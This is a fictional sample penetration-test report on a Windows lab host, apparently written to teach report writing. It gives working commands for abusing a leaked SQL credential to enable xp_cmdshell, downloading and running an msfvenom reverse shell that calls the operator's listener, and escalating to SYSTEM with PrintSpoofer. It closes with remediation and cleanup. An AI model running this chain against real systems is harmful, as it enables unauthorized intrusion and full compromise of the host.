---
title: "Windows standalone - report writing sample"
author: "Fictional reference material"
---

<div class="sample-banner">FICTIONAL TRAINING SAMPLE - invented hosts, credentials, findings and transcripts. No assessment was performed. Evidence filenames are illustrative slots, not supplied screenshots.</div>

# WIN01 - Windows standalone

## Result and scope

This fictional assessment obtained an interactive service-account shell on **WIN01, 192.0.2.20**, then a SYSTEM shell. An exposed application configuration provided SQL credentials. The SQL login held `sysadmin`; manually enabled command execution produced the initial operating-system shell. The service account held an impersonation privilege usable by the selected local escalation technique in this particular lab configuration.

| Field | Scenario value |
|---|---|
| Authorized target | WIN01 / 192.0.2.20 |
| Selected services | HTTP 8080; MSSQL 1433 |
| Operator listener | 198.51.100.10:4444; documentation-only address |
| Initial OS identity | `nt service\mssqlserver` |
| Final OS identity | `nt authority\system` |
| Assumed lab OS/build | Windows Server 2019, build 17763 |

## 1. Initial observation and credential validation

```sh
nmap -Pn -sV -p8080,1433 -oA evidence/win01-services 192.0.2.20
curl -i http://192.0.2.20:8080/backup/appsettings.json
```

The fictional configuration response contained a SQL connection string naming `app_sql` and the password `Fictional-SQL-Only!`. **WIN-E01** should preserve the response and endpoint. Credential disclosure was confirmed by the file contents, and credential validity was confirmed by the subsequent SQL login; neither follows from a service banner alone.

```sh
impacket-mssqlclient 'app_sql:Fictional-SQL-Only!@192.0.2.20'
```

Inside the SQL client:

```sql
SELECT ORIGINAL_LOGIN(), SYSTEM_USER, IS_SRVROLEMEMBER('sysadmin');
EXEC sp_configure 'show advanced options';
EXEC sp_configure 'xp_cmdshell';
```

The fictional role check returned `1`. The initial configuration showed both settings disabled; these initial values were recorded for cleanup. The session could therefore enable the feature deliberately:

```sql
EXEC sp_configure 'show advanced options', 1;
RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1;
RECONFIGURE;
EXEC xp_cmdshell 'whoami';
```

Illustrative identity result: `nt service\mssqlserver`. **WIN-E02** should show the authenticated login, role query and returned OS identity. A SQL command result is useful diagnostic evidence, but the proof collection below uses an interactive shell.

## 2. Interactive foothold

A plain, non-Meterpreter callback was generated on the operator workstation:

```sh
mkdir -p transfer
msfvenom -p windows/x64/shell_reverse_tcp \
  LHOST=198.51.100.10 LPORT=4444 -f exe -o transfer/callback.exe
sha256sum transfer/callback.exe
```

The exact generated command and the **observed** output hash belong in a real report. This sample does not invent a binary hash. No generated payload was executed while preparing these documents.

In separate operator terminals:

```sh
nc -lvnp 4444
python3 -m http.server 8000 --bind 198.51.100.10 --directory transfer
```

In the SQL session, the scenario's service account had a writable `C:\Windows\Temp` directory and outbound access to the operator's HTTP/listener ports:

```sql
EXEC xp_cmdshell 'powershell -NoProfile -Command "Invoke-WebRequest http://198.51.100.10:8000/callback.exe -OutFile C:\Windows\Temp\callback.exe"';
EXEC xp_cmdshell 'cmd /c start "" C:\Windows\Temp\callback.exe';
```

The callback connected to the waiting terminal. In this fictional lab, the user proof was assigned to `C:\Users\Public\Desktop\local.txt` and was readable by the service account. The following commands were entered in that interactive shell:

```bat
whoami
hostname
ipconfig
type C:\Users\Public\Desktop\local.txt
```

The illustrative output identifies `nt service\mssqlserver`, `WIN01`, address `192.0.2.20`, and `FICTIONAL-WIN01-USER-PROOF`. **WIN-E03** should preserve those values together. The file path is a scenario fact, not an assumed universal proof location.


## 3. Privilege escalation and administrative proof

The following commands were issued in the callback shell:

```bat
whoami
whoami /priv
systeminfo
```

The captured privilege list showed `SeImpersonatePrivilege` enabled. The scenario uses a Server 2019 lab configuration on which the selected PrintSpoofer build and required service behavior are compatible. The presence of the privilege by itself does not establish that the exploit will succeed on a different build or configuration.

The unmodified x64 PrintSpoofer release was obtained from:

[itm4n/PrintSpoofer releases](https://github.com/itm4n/PrintSpoofer/releases)

The report should identify the release used and the locally observed SHA256. Because the supplied executable is unmodified, the source URL and build identification are recorded; no fictitious source modification is claimed.

The binary was served from the same operator transfer directory, then retrieved and invoked in the existing shell:

```bat
powershell -NoProfile -Command "Invoke-WebRequest http://198.51.100.10:8000/PrintSpoofer64.exe -OutFile C:\Windows\Temp\PrintSpoofer64.exe"
certutil -hashfile C:\Windows\Temp\PrintSpoofer64.exe SHA256
C:\Windows\Temp\PrintSpoofer64.exe -i -c cmd.exe
```

In the resulting shell:

```bat
whoami
hostname
ipconfig
type C:\Users\Administrator\Desktop\proof.txt
```

Illustrative transcript:

```text
C:\Windows\system32>whoami
nt authority\system
C:\Windows\system32>hostname
WIN01
C:\Windows\system32>ipconfig
IPv4 Address . . . . . . . . . . . : 192.0.2.20
C:\Windows\system32>type C:\Users\Administrator\Desktop\proof.txt
FICTIONAL-WIN01-ADMIN-PROOF
```

**WIN-E04** should show the initial privilege state and the elevation command. **WIN-E05** should show SYSTEM identity, the target IP and proof contents in the interactive shell. A “success” message from a tool is corroborative; the changed identity and access to the original proof file establish the outcome in this scenario.

## 4. Impact and remediation

The disclosure crossed three boundaries: unauthenticated HTTP access to a secret, a SQL login with excessive server privileges, and a service context that could become SYSTEM in the lab configuration. Remediation should address each boundary: remove and rotate the disclosed secret, reduce the application's SQL privileges, and harden/update the service configuration and operating system. Disabling one SQL feature does not correct the leaked credential or excessive role membership.

## 5. Changes and cleanup

Two SQL settings were changed from their recorded initial value of `0` to `1`. After evidence capture, the original settings were restored from the SQL session:

```sql
EXEC sp_configure 'xp_cmdshell', 0;
RECONFIGURE;
EXEC sp_configure 'show advanced options', 0;
RECONFIGURE;
```

Both temporary executables were removed after their processes ended. If a running callback holds a file open, removal must be verified after that process exits. The report should record any artifact that remains rather than assert blanket cleanup. The operator HTTP server and listener were stopped. No service account password was changed.

| Evidence | Content to preserve |
|---|---|
| WIN-E01 | Configuration URL and credential disclosure |
| WIN-E02 | SQL principal, role membership, initial settings, OS command identity |
| WIN-E03 | Interactive foothold identity and target IP |
| WIN-E04 | Privilege enumeration, tool/build identity, elevation invocation |
| WIN-E05 | SYSTEM identity, target IP and administrative proof |
| WIN-E06 | SQL settings restored and temporary-file deletion verified |

